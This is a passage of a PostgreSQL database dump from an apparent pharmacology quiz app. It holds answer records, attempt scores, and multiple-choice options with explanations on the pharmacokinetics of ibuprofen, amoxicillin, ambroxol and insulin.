ans-1792604906710-t6vvxy	attempt-1792604906588-3nw5ue	q3	opt3-c	f	2026-10-21 23:18:26.590426+05:30
ans-1792604906711-hj5wer	attempt-1792604906588-3nw5ue	q4	opt4-b	f	2026-10-21 23:18:26.590426+05:30
ans-1792604906712-9bssu4	attempt-1792604906588-3nw5ue	q5	opt5-a	f	2026-10-21 23:18:26.590426+05:30
ans-1792605029260-00zkvj	attempt-1792605029255-ewr721	q1	opt1-a	f	2026-10-21 23:20:29.257035+05:30
ans-1792605385464-nomulb	attempt-1792605385417-yacfsq	q1	opt1-a	f	2026-10-21 23:26:25.418673+05:30
ans-1792605385476-f7qhhf	attempt-1792605385417-yacfsq	q2	opt2-d	f	2026-10-21 23:26:25.418673+05:30
ans-1792605385478-y4gzj9	attempt-1792605385417-yacfsq	q3	opt3-a	t	2026-10-21 23:26:25.418673+05:30
ans-1792605385480-t528ph	attempt-1792605385417-yacfsq	q4	opt4-d	f	2026-10-21 23:26:25.418673+05:30
ans-1792605385481-7h4qsy	attempt-1792605385417-yacfsq	q5	opt5-b	t	2026-10-21 23:26:25.418673+05:30
ans-1792639619407-65i2ca	attempt-1792639619236-sgc4xu	q1	opt1-a	f	2026-10-22 08:56:59.237491+05:30
ans-1792639619418-qr17ro	attempt-1792639619236-sgc4xu	q2	opt2-c	f	2026-10-22 08:56:59.237491+05:30
ans-1792639619419-lsudn1	attempt-1792639619236-sgc4xu	q3	opt3-b	f	2026-10-22 08:56:59.237491+05:30
ans-1792639619420-roaup5	attempt-1792639619236-sgc4xu	q4	opt4-a	t	2026-10-22 08:56:59.237491+05:30
ans-1792639619421-y33stw	attempt-1792639619236-sgc4xu	q5	opt5-c	f	2026-10-22 08:56:59.237491+05:30
ans-1792662993656-3ffgn8	attempt-1792662993580-yl01lt	q1	opt1-a	f	2026-10-22 15:26:33.581021+05:30
ans-1792662993660-w27l5j	attempt-1792662993580-yl01lt	q2	opt2-a	f	2026-10-22 15:26:33.581021+05:30
ans-1792662993661-wp8g0f	attempt-1792662993580-yl01lt	q3	opt3-c	f	2026-10-22 15:26:33.581021+05:30
ans-1792662993661-9x54wm	attempt-1792662993580-yl01lt	q4	opt4-a	t	2026-10-22 15:26:33.581021+05:30
ans-1792662993662-s4qt8j	attempt-1792662993580-yl01lt	q5	opt5-d	f	2026-10-22 15:26:33.581021+05:30
ans-1792663807810-o0ms68	attempt-1792663807808-xsgrub	q1	opt1-b	t	2026-10-22 15:40:07.809603+05:30
ans-1792663807831-l0zyvz	attempt-1792663807808-xsgrub	q2	opt2-c	f	2026-10-22 15:40:07.809603+05:30
ans-1792663807832-2e6x84	attempt-1792663807808-xsgrub	q3	opt3-d	f	2026-10-22 15:40:07.809603+05:30
ans-1792663807832-ogps77	attempt-1792663807808-xsgrub	q4	opt4-d	f	2026-10-22 15:40:07.809603+05:30
ans-1792663807833-zkq3bl	attempt-1792663807808-xsgrub	q5	opt5-c	f	2026-10-22 15:40:07.809603+05:30
ans-1792663845155-5ga9rz	attempt-1792663845155-kwovdt	q1	opt1-a	f	2026-10-22 15:40:45.156443+05:30
ans-1792663845175-5sbnmt	attempt-1792663845155-kwovdt	q2	opt2-b	t	2026-10-22 15:40:45.156443+05:30
ans-1792663845175-ktiowy	attempt-1792663845155-kwovdt	q3	opt3-d	f	2026-10-22 15:40:45.156443+05:30
ans-1792663845175-7xso26	attempt-1792663845155-kwovdt	q4	opt4-c	f	2026-10-22 15:40:45.156443+05:30
ans-1792663845175-s47zh6	attempt-1792663845155-kwovdt	q5	opt5-b	t	2026-10-22 15:40:45.156443+05:30
ans-1792664370078-4g679z	attempt-1792664370072-egxbyz	q1	opt1-a	f	2026-10-22 15:49:30.073045+05:30
ans-1792664370081-vkmfjy	attempt-1792664370072-egxbyz	q2	opt2-d	f	2026-10-22 15:49:30.073045+05:30
ans-1792664370081-3rf0q0	attempt-1792664370072-egxbyz	q3	opt3-c	f	2026-10-22 15:49:30.073045+05:30
ans-1792664370082-qtt5ls	attempt-1792664370072-egxbyz	q4	opt4-b	f	2026-10-22 15:49:30.073045+05:30
ans-1792664370082-8ysyko	attempt-1792664370072-egxbyz	q5	opt5-d	f	2026-10-22 15:49:30.073045+05:30
ans-1792665343666-1j37sx	attempt-1792665343663-betp2r	ins-q1	ins-opt1-b	f	2026-10-22 16:05:43.664428+05:30
ans-1792665343668-xhafcj	attempt-1792665343663-betp2r	ins-q2	ins-opt2-c	f	2026-10-22 16:05:43.664428+05:30
ans-1792665343669-dgdtdt	attempt-1792665343663-betp2r	ins-q3	ins-opt3-b	f	2026-10-22 16:05:43.664428+05:30
ans-1792665343669-s21dak	attempt-1792665343663-betp2r	ins-q4	ins-opt4-a	t	2026-10-22 16:05:43.664428+05:30
ans-1792665343669-n1r0il	attempt-1792665343663-betp2r	ins-q5	ins-opt5-c	f	2026-10-22 16:05:43.664428+05:30
ans-1792665522965-o809va	attempt-1792665522945-5oddsn	ins-q1	ins-opt1-b	f	2026-10-22 16:08:42.945848+05:30
ans-1792665522968-a5tr3j	attempt-1792665522945-5oddsn	ins-q2	ins-opt2-c	f	2026-10-22 16:08:42.945848+05:30
ans-1792665522968-c1pdp4	attempt-1792665522945-5oddsn	ins-q3	ins-opt3-b	f	2026-10-22 16:08:42.945848+05:30
ans-1792665522969-h41056	attempt-1792665522945-5oddsn	ins-q4	ins-opt4-a	t	2026-10-22 16:08:42.945848+05:30
ans-1792665522969-zmghkh	attempt-1792665522945-5oddsn	ins-q5	ins-opt5-c	f	2026-10-22 16:08:42.945848+05:30
ans-1792670666000-lpgp2q	attempt-1792670665960-8mq8jt	q1	opt1-a	f	2026-10-22 17:34:25.96147+05:30
ans-1792672130810-54jmpb	attempt-1792672130805-36i6gh	q1	opt1-a	f	2026-10-22 17:58:50.806228+05:30
ans-1792673687025-c7vchq	attempt-1792673687006-gllzy2	q1	opt1-b	t	2026-10-22 18:24:47.007824+05:30
ans-1792673687035-ktn1ie	attempt-1792673687006-gllzy2	q2	opt2-b	t	2026-10-22 18:24:47.007824+05:30
ans-1792673687036-gt9c2e	attempt-1792673687006-gllzy2	q3	opt3-a	t	2026-10-22 18:24:47.007824+05:30
ans-1792673687038-8mzbqs	attempt-1792673687006-gllzy2	q4	opt4-a	t	2026-10-22 18:24:47.007824+05:30
ans-1792673687039-46vl0c	attempt-1792673687006-gllzy2	q5	opt5-b	t	2026-10-22 18:24:47.007824+05:30
ans-1792674992032-1aqyh4	attempt-1792674992022-m0by3h	q1	opt1-a	f	2026-10-22 18:46:32.023275+05:30
ans-1792676349697-j15fbv	attempt-1792676349691-boni5t	q1	opt1-a	f	2026-10-22 19:09:09.69245+05:30
ans-1792682555992-ekzb35	attempt-1792682555975-hqwo88	q1	opt1-a	f	2026-10-22 20:52:35.976318+05:30
ans-1792683508059-ot5e7v	attempt-1792683508041-5tpxvf	q1	opt1-a	f	2026-10-22 21:08:28.042017+05:30
ans-1792685386230-z5yhon	attempt-1792685386198-sq5tl7	q1	opt1-a	f	2026-10-22 21:39:46.199208+05:30
ans-1792688336919-he9dpo	attempt-1792688336874-z0lcp5	q1	opt1-b	t	2026-10-22 22:28:56.874632+05:30
ans-1792688336922-dj6x4b	attempt-1792688336874-z0lcp5	q2	opt2-a	f	2026-10-22 22:28:56.874632+05:30
ans-1792688336923-6x66us	attempt-1792688336874-z0lcp5	q3	opt3-c	f	2026-10-22 22:28:56.874632+05:30
ans-1792688336924-lh47fz	attempt-1792688336874-z0lcp5	q4	opt4-b	f	2026-10-22 22:28:56.874632+05:30
ans-1792688336925-mft78q	attempt-1792688336874-z0lcp5	q5	opt5-b	t	2026-10-22 22:28:56.874632+05:30
ans-1792723028279-nytimt	attempt-1792723028210-lvtajx	q1	opt1-b	t	2026-10-23 08:07:08.212353+05:30
ans-1792723028288-7k1jgf	attempt-1792723028210-lvtajx	q2	opt2-c	f	2026-10-23 08:07:08.212353+05:30
ans-1792723028289-b8w2sx	attempt-1792723028210-lvtajx	q3	opt3-c	f	2026-10-23 08:07:08.212353+05:30
ans-1792723028290-9kl2je	attempt-1792723028210-lvtajx	q4	opt4-a	t	2026-10-23 08:07:08.212353+05:30
ans-1792723028292-77jz1j	attempt-1792723028210-lvtajx	q5	opt5-c	f	2026-10-23 08:07:08.212353+05:30
ans-1792726012007-4risdk	attempt-1792726011925-xihevn	q1	opt1-b	t	2026-10-23 08:56:51.925775+05:30
ans-1792726012020-u8f8ec	attempt-1792726011925-xihevn	q2	opt2-d	f	2026-10-23 08:56:51.925775+05:30
ans-1792726012020-zq4ndm	attempt-1792726011925-xihevn	q3	opt3-a	t	2026-10-23 08:56:51.925775+05:30
ans-1792726012021-z7maa1	attempt-1792726011925-xihevn	q4	opt4-c	f	2026-10-23 08:56:51.925775+05:30
ans-1792726012021-c11bn9	attempt-1792726011925-xihevn	q5	opt5-b	t	2026-10-23 08:56:51.925775+05:30
ans-1792764768941-8b6p2n	attempt-1792764768921-ixp6vu	q1	opt1-a	f	2026-10-23 19:42:48.922554+05:30
ans-1792765188246-98s8vf	attempt-1792765188242-qgk3tn	q1	opt1-c	f	2026-10-23 19:49:48.244+05:30
ans-1792765188252-vmezof	attempt-1792765188242-qgk3tn	q2	opt2-b	t	2026-10-23 19:49:48.244+05:30
ans-1792765188253-zmql34	attempt-1792765188242-qgk3tn	q3	opt3-b	f	2026-10-23 19:49:48.244+05:30
ans-1792765188254-hli330	attempt-1792765188242-qgk3tn	q4	opt4-d	f	2026-10-23 19:49:48.244+05:30
ans-1792765188255-00zgjg	attempt-1792765188242-qgk3tn	q5	opt5-b	t	2026-10-23 19:49:48.244+05:30
ans-1793331983071-pofsao	attempt-1793331983064-awlz6v	q1	opt1-a	f	2026-10-30 09:16:23.065284+05:30
ans-1793331983082-5g1rxz	attempt-1793331983064-awlz6v	q2	opt2-d	f	2026-10-30 09:16:23.065284+05:30
ans-1793331983082-fzvuyp	attempt-1793331983064-awlz6v	q3	opt3-c	f	2026-10-30 09:16:23.065284+05:30
ans-1793331983082-olmbj4	attempt-1793331983064-awlz6v	q4	opt4-a	t	2026-10-30 09:16:23.065284+05:30
ans-1793331983083-p8oxy3	attempt-1793331983064-awlz6v	q5	opt5-c	f	2026-10-30 09:16:23.065284+05:30
\.


--
-- Data for Name: quiz_attempts; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.quiz_attempts (id, quiz_id, user_id, score, total_questions, correct_answers, passed, completed_at, created_at) FROM stdin;
attempt-1792115982888-ah43xh	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-16 07:29:42.888+05:30	2026-10-16 07:29:42.888476+05:30
attempt-1792118986874-82rfzb	quiz-ibuprofen-001	usr-a649804d39f7a4a4	40.00	5	2	f	2026-10-16 08:19:46.874+05:30	2026-10-16 08:19:46.875951+05:30
attempt-1792604906588-3nw5ue	quiz-ibuprofen-001	usr-5e5ae4c215e37692	20.00	5	1	f	2026-10-21 23:18:26.588+05:30	2026-10-21 23:18:26.590426+05:30
attempt-1792605029255-ewr721	quiz-ibuprofen-001	usr-5e5ae4c215e37692	0.00	5	0	f	2026-10-21 23:20:29.255+05:30	2026-10-21 23:20:29.257035+05:30
attempt-1792605385417-yacfsq	quiz-ibuprofen-001	usr-5e5ae4c215e37692	40.00	5	2	f	2026-10-21 23:26:25.417+05:30	2026-10-21 23:26:25.418673+05:30
attempt-1792639619236-sgc4xu	quiz-ibuprofen-001	usr-5e5ae4c215e37692	20.00	5	1	f	2026-10-22 08:56:59.236+05:30	2026-10-22 08:56:59.237491+05:30
attempt-1792662993580-yl01lt	quiz-ibuprofen-001	usr-5e5ae4c215e37692	20.00	5	1	f	2026-10-22 15:26:33.58+05:30	2026-10-22 15:26:33.581021+05:30
attempt-1792663807808-xsgrub	quiz-ibuprofen-001	usr-5e5ae4c215e37692	20.00	5	1	f	2026-10-22 15:40:07.808+05:30	2026-10-22 15:40:07.809603+05:30
attempt-1792663845155-kwovdt	quiz-ibuprofen-001	usr-5e5ae4c215e37692	40.00	5	2	f	2026-10-22 15:40:45.154+05:30	2026-10-22 15:40:45.156443+05:30
attempt-1792664370072-egxbyz	quiz-ibuprofen-001	usr-5e5ae4c215e37692	0.00	5	0	f	2026-10-22 15:49:30.072+05:30	2026-10-22 15:49:30.073045+05:30
attempt-1792665343663-betp2r	quiz-insulin-004	usr-5e5ae4c215e37692	20.00	5	1	f	2026-10-22 16:05:43.663+05:30	2026-10-22 16:05:43.664428+05:30
attempt-1792665522945-5oddsn	quiz-insulin-004	usr-5e5ae4c215e37692	20.00	5	1	f	2026-10-22 16:08:42.945+05:30	2026-10-22 16:08:42.945848+05:30
attempt-1792670665960-8mq8jt	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-22 17:34:25.96+05:30	2026-10-22 17:34:25.96147+05:30
attempt-1792672130805-36i6gh	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-22 17:58:50.805+05:30	2026-10-22 17:58:50.806228+05:30
attempt-1792673687006-gllzy2	quiz-ibuprofen-001	usr-d7308afe7dcfd65f	100.00	5	5	t	2026-10-22 18:24:47.006+05:30	2026-10-22 18:24:47.007824+05:30
attempt-1792674992022-m0by3h	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-22 18:46:32.022+05:30	2026-10-22 18:46:32.023275+05:30
attempt-1792676349691-boni5t	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-22 19:09:09.691+05:30	2026-10-22 19:09:09.69245+05:30
attempt-1792682555975-hqwo88	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-22 20:52:35.975+05:30	2026-10-22 20:52:35.976318+05:30
attempt-1792683508041-5tpxvf	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-22 21:08:28.041+05:30	2026-10-22 21:08:28.042017+05:30
attempt-1792685386198-sq5tl7	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-22 21:39:46.198+05:30	2026-10-22 21:39:46.199208+05:30
attempt-1792688336874-z0lcp5	quiz-ibuprofen-001	usr-5e5ae4c215e37692	40.00	5	2	f	2026-10-22 22:28:56.874+05:30	2026-10-22 22:28:56.874632+05:30
attempt-1792723028210-lvtajx	quiz-ibuprofen-001	usr-ebf48f2199daab87	40.00	5	2	f	2026-10-23 08:07:08.21+05:30	2026-10-23 08:07:08.212353+05:30
attempt-1792726011925-xihevn	quiz-ibuprofen-001	usr-5e5ae4c215e37692	60.00	5	3	f	2026-10-23 08:56:51.925+05:30	2026-10-23 08:56:51.925775+05:30
attempt-1792764768921-ixp6vu	quiz-ibuprofen-001	user-contract-learner-a	0.00	5	0	f	2026-10-23 19:42:48.921+05:30	2026-10-23 19:42:48.922554+05:30
attempt-1792765188242-qgk3tn	quiz-ibuprofen-001	usr-5ed7afb408b0ffda	40.00	5	2	f	2026-10-23 19:49:48.242+05:30	2026-10-23 19:49:48.244+05:30
attempt-1793331983064-awlz6v	quiz-ibuprofen-001	usr-5e5ae4c215e37692	20.00	5	1	f	2026-10-30 09:16:23.064+05:30	2026-10-30 09:16:23.065284+05:30
\.


--
-- Data for Name: quiz_options; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.quiz_options (id, question_id, option_text, is_correct, explanation, needs_scientific_review, created_at, updated_at) FROM stdin;
opt2-b	q2	It delays gastric emptying, prolonging Tmax without significantly altering total AUC	t	Food delays gastric emptying, which slows initial absorption rate and delays peak plasma concentration (Tmax) from ~1-1.5 h to ~2.5-3.0 h without significantly reducing total systemic bioavailability (AUC ~85-90%).	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt2-c	q2	It converts Ibuprofen into an irreversible enzyme blocker	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt2-d	q2	It increases peak plasma concentration tenfold	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt3-a	q3	Reversible competitive inhibition of cyclooxygenase enzymes (COX-1 and COX-2)	t	(S)-Ibuprofen reversibly blocks the arachidonic acid channel of COX-1 and COX-2, inhibiting downstream synthesis of pro-inflammatory prostaglandins (PGE2, PGF2α).	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt3-b	q3	Irreversible acetylation of platelet cyclooxygenase serine residues	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt3-c	q3	Agonism of peripheral opioid mu-receptors	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt3-d	q3	Selective allosteric opening of voltage-gated chloride channels	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt4-a	q4	Extensively bound to serum albumin (>99% protein binding)	t	Ibuprofen is over 99% bound to plasma albumin at therapeutic concentrations, resulting in a low apparent volume of distribution (~0.12-0.15 L/kg).	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt4-b	q4	Freely dissolved as an unbound neutral molecule	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt4-c	q4	Bound to red blood cell hemoglobin beta-chains	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt4-d	q4	Encapsulated inside chylomicrons and low-density lipoproteins	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt5-a	q5	Biliary excretion of unchanged parent compound into feces	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt5-b	q5	Glomerular filtration of oxidative (carboxy/hydroxy) and glucuronide metabolites into urine	t	Less than 1% of ibuprofen is excreted unchanged; more than 90% is eliminated renally as oxidative metabolites (2-hydroxy and 2-carboxy-ibuprofen) and acyl-glucuronide conjugates.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt5-c	q5	Direct pulmonary evaporation via alveolar expiration	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt5-d	q5	Metabolism by intestinal brush-border peptidases	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt1-a	amox-q1	Inhibition of bacterial cell wall peptidoglycan synthesis via penicillin-binding protein (PBP) binding	t	Amoxicillin binds PBPs (specifically PBP-1A, 1B, 2), inhibiting transpeptidase cross-linking of peptidoglycan chains and triggering autolytic enzyme activity.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt1-b	amox-q1	Binding to the 30S ribosomal subunit to block bacterial protein translation	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt1-c	amox-q1	Inhibition of topoisomerase II (DNA gyrase) preventing DNA replication	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt1-d	amox-q1	Disruption of outer bacterial membrane lipid A integrity	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt2-a	amox-q2	Saturable, carrier-mediated active uptake via the peptide transporter PEPT1 (SLC15A1)	t	As an amino-penicillin mimicking dipeptides, amoxicillin utilizes the proton-coupled oligopeptide transporter 1 (PEPT1) in the duodenum and jejunum, yielding ~75-90% oral bioavailability.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt2-b	amox-q2	Passive transcellular diffusion governed solely by high lipophilicity	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt2-c	amox-q2	Receptor-mediated endocytosis via sodium-glucose cotransporter 1 (SGLT1)	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt2-d	amox-q2	Paracellular filtration through tight junctions in the descending colon	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt3-a	amox-q3	Food causes a dramatic 80% decrease in systemic AUC, requiring strict fasting	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt3-b	amox-q3	Food does not significantly alter total systemic absorption (AUC), allowing administration with or without meals	t	Unlike ampicillin, amoxicillin absorption is stable in the presence of food; overall AUC is preserved, although peak plasma concentration (Cmax) may be slightly delayed.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt3-c	amox-q3	High-fat meals double the bioavailability through lipid micellar solubilization	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt3-d	amox-q3	Gastric food contents irreversibly cleave the beta-lactam ring prior to emptying	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt4-a	amox-q4	Renal elimination of unchanged drug (60–80%) via glomerular filtration and organic anion tubular secretion	t	Approximately 60–80% of an oral amoxicillin dose is excreted unchanged in the urine within 6 to 8 hours. Active tubular secretion can be competitively inhibited by probenecid.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt4-b	amox-q4	Extensive hepatic cytochrome P450 CYP3A4 oxidation into inactive quinones	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt4-c	amox-q4	Sequestration and degradation within pulmonary alveolar macrophages	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt4-d	amox-q4	Excretion in sweat and tears via exocrine eccrine glands	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt5-a	amox-q5	Production of beta-lactamase enzymes that hydrolyze the beta-lactam ring	t	Bacterial beta-lactamases cleave the four-membered cyclic amide ring of amoxicillin, rendering it ineffective unless protected by an inhibitor like clavulanic acid.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt5-b	amox-q5	Downregulation of mammalian PEPT1 transporters in host enterocytes	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt5-c	amox-q5	Accelerated renal clearance induced by bacterial endotoxins	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-opt5-d	amox-q5	Efflux exclusively mediated by host P-glycoprotein across the blood-brain barrier	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt1-a	amb-q1	Stimulation of pulmonary surfactant production by alveolar type II pneumocytes and serous bronchial gland secretion	t	Ambroxol stimulates alveolar type II pneumocytes to synthesize and discharge surfactant from lamellar bodies, lowering mucus surface tension and enhancing mucociliary clearance.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt1-b	amb-q1	Direct chemical cleavage of disulfide bonds across cross-linked mucin fibers	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt1-c	amb-q1	Central inhibition of the medullary brainstem cough center	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt1-d	amb-q1	Beta-2 adrenergic bronchodilation of bronchial smooth muscle cells	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt2-a	amb-q2	High volume of distribution with significant tissue accumulation in lung parenchyma (lung-to-plasma ratio > 2.5)	t	Ambroxol exhibits a high volume of distribution (~550 L) due to lysosomotropism in alveolar and bronchial tissues, concentrating 2.5 to 5-fold higher in lung tissue compared to plasma.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt1-c	q1	Kidney glomeruli	f	\N	f	2026-10-16 07:03:07.382577+05:30	2026-10-16 08:58:54.057641+05:30
opt1-d	q1	Oral cavity epithelium	f	\N	f	2026-10-16 07:03:07.382577+05:30	2026-10-16 08:58:54.991552+05:30
opt2-a	q2	It permanently destroys drug bioavailability	f	\N	f	2026-10-16 07:03:07.382577+05:30	2026-10-16 09:04:56.032551+05:30
amb-opt2-b	amb-q2	Strict limitation to intravascular plasma volume with zero tissue penetration	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt2-c	amb-q2	Selective accumulation in subcutaneous adipose tissue with minimal pulmonary access	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt2-d	amb-q2	Complete blood-brain barrier sequestration with rapid central nervous system toxicity	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt3-a	amb-q3	Rapid systemic absorption with peak plasma concentration (Tmax) achieved at 1.0 to 2.5 hours and absolute bioavailability of ~70–80%	t	Clinical PK studies demonstrate that oral ambroxol is rapidly absorbed, reaching peak plasma levels within 1.0 to 2.5 hours with ~70–80% absolute bioavailability after first-pass metabolism. (Liquid gastric transit of ~15 min in BioLumen is an educational simulation approximation).	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt3-b	amb-q3	Delayed systemic peak requiring 24 to 48 hours for detection in bloodstream	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt3-c	amb-q3	Near-zero oral bioavailability (<2%) requiring intravenous injection exclusively	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt3-d	amb-q3	Immediate peak at 60 seconds with total clearance completed within 5 minutes	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt4-a	amb-q4	CYP3A4-mediated oxidation and glucuronidation into dibromoanthranilic acid and polar conjugates	t	Ambroxol undergoes hepatic biotransformation largely mediated by CYP3A4, generating dibromoanthranilic acid (via oxidative cleavage) and glucuronide conjugates.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt4-b	amb-q4	Exclusive plasma butyrylcholinesterase hydrolysis	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt4-c	amb-q4	Bacterial beta-glucuronidase activation inside the cecum	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt4-d	amb-q4	Monoamine oxidase type B oxidative deamination	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt5-a	amb-q5	Renal excretion of polar water-soluble metabolites (~85–90%), with less than 10% cleared as unchanged parent drug	t	Over 85% of an administered ambroxol dose is eliminated renally as glucuronide and hydroxylated conjugates, with parent drug excretion accounting for under 10%.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt5-b	amb-q5	Exclusively via exhalation of gaseous volatile breakdown products	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt5-c	amb-q5	Complete precipitation as insoluble biliary stones in the gallbladder	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-opt5-d	amb-q5	Dermal sequestration and elimination through epidermal desquamation	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt1-a	ins-q1	Binding to extracellular alpha-subunits activating beta-subunit tyrosine kinase auto-phosphorylation and IRS recruitment	t	Insulin binds the extracellular alpha-subunits of the heterotetrameric receptor, releasing basal inhibition on the intracellular beta-subunits, which autophosphorylate and recruit IRS-1/2 to stimulate PI3K-Akt signaling.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt1-b	ins-q1	Direct passive entry through nuclear pore complexes to regulate mRNA transcription	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt1-c	ins-q1	Opening of ligand-gated calcium channels across the mitochondrial inner membrane	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt1-d	ins-q1	Allosteric degradation of circulating glucagon molecules in blood plasma	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt2-a	ins-q2	Zinc-stabilized hexamers in the formulation must dissociate into dimers and monomers before entering capillary fenestrations	t	At pharmaceutical concentrations (~100 U/mL), regular human insulin exists as hexamers coordinated with zinc ions. Hexamer dissociation into absorbable monomers is rate-limiting, delaying onset by 30 to 60 minutes.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt2-b	ins-q2	Subcutaneous adipocytes irreversibly destroy 95% of injected insulin molecules	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt2-c	ins-q2	Insulin requires activation by gastric acid before becoming biologically active	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt2-d	ins-q2	The drug must first be converted into a prodrug in the spleen	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt3-a	ins-q3	Liver (receptor-mediated endocytosis and IDE) and Kidneys (glomerular filtration and proximal tubular degradation)	t	For subcutaneous insulin delivery, the liver and kidneys each clear approximately 40–50% and 30–40% via insulin-degrading enzyme (IDE) and receptor-mediated endocytosis followed by proximal tubular reabsorption.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
